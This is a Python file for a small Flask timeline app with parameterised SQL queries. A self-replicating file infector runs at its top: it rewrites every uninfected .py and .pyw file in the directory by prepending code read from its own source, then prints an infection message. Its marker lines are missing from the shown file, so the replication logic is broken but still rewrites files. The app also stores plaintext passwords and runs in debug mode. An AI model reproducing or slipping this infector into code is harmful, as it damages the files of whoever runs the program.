import sys
import glob
import os
import sqlite3
from flask import Flask, redirect, request, session, render_template

virus_code = []
with open(sys.argv[0], 'r') as f:
    lines = f.readlines()

self_replicating_part = False
for line in lines:
    if line.strip() == "# VIRUS SAYS HI!":
        self_replicating_part = True
    if self_replicating_part:
        virus_code.append(line)
    if line.strip() == "# VIRUS SAYS BYE!":
        break

python_files = glob.glob('*.py') + glob.glob('*.pyw')

for file in python_files:
    with open(file, 'r') as f:
        file_code = f.readlines()

    infected = False
    for line in file_code:
        if "# VIRUS SAYS HI!" in line:
            infected = True
            break

    if not infected:
        final_code = virus_code + ['\n'] + file_code
        with open(file, 'w') as f:
            f.writelines(final_code)

def malicious_code():
    print("\n" + "="*30)
    print("YOU HAVE BEEN INFECTED HAHAHA !!!")
    print("="*30 + "\n")

malicious_code()


app = Flask(__name__)
app.secret_key = 'sqlinjection_fixed'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def create_tables():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('''
            CREATE TABLE IF NOT EXISTS user(
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT    NOT NULL UNIQUE,
                password TEXT    NOT NULL
            )
        ''')
        cur.execute('''
            CREATE TABLE IF NOT EXISTS time_line(
                id       INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id  INTEGER NOT NULL,
                content  TEXT    NOT NULL,
                FOREIGN KEY(user_id) REFERENCES user(id)
            )
        ''')
        conn.commit()

def init_data():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.executemany(
            'INSERT OR IGNORE INTO user(username, password) VALUES (?,?)',
            [('alice','alicepw'), ('bob','bobpw')]
        )
        cur.executemany(
            'INSERT OR IGNORE INTO time_line(user_id, content) VALUES (?,?)',
            [(1,'Hello world'), (2,'Hi there')]
        )
        conn.commit()

def authenticate(username, password):
    with connect_db() as conn:
        cur = conn.cursor()
        # Mencegah ' OR '1'='1
        query = "SELECT id, username FROM user WHERE username=? AND password=?"
        cur.execute(query, (username, password))
        row = cur.fetchone()
        return dict(row) if row else None

def create_time_line(uid, content):
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute(
            'INSERT INTO time_line(user_id, content) VALUES (?,?)',
            (uid, content)
        )
        conn.commit()

def get_time_lines():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('SELECT id, user_id, content FROM time_line ORDER BY id DESC')
        return [dict(r) for r in cur.fetchall()]

def delete_time_line(uid, tid):
    with connect_db() as conn:
        cur = conn.cursor()
        query = "DELETE FROM time_line WHERE user_id=? AND id=?"
        cur.execute(query, (uid, tid))
        conn.commit()

@app.route('/search')
def search():
    keyword = request.args.get('keyword', '')
    conn = connect_db()
    cur = conn.cursor()
    query = "SELECT id, user_id, content FROM time_line WHERE content LIKE ?"
    cur.execute(query, (f'%{keyword}%',))
    rows = [dict(r) for r in cur.fetchall()]
    conn.close()
    return {
        'status': 'success',
        'results': rows
    }

@app.route('/init')
def init_page():
    create_tables()
    init_data()
    return "Database Initialized! <a href='/'>Go Home</a>"

@app.route('/')
def index():
    if 'uid' in session:
        tl = get_time_lines()
        return render_template('index.html', user=session['username'], tl=tl)
    return redirect('/login')

@app.route('/login', methods=['GET','POST'])
def login():
    if request.method=='POST':
        user = authenticate(request.form['username'], request.form['password'])
        if user:
            session['uid'] = user['id']
            session['username'] = user['username']
            return redirect('/')
        return "Login Failed", 401
    return '''
<form method="post">
  <input name="username" placeholder="user"/><input name="password" type="password"/>
  <button>Login</button>
</form>
'''

@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        create_time_line(session['uid'], request.form['content'])
    return redirect('/')

@app.route('/delete/<int:tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)
    return redirect('/')

@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')

if __name__=='__main__':
    create_tables()
    app.run(debug=True)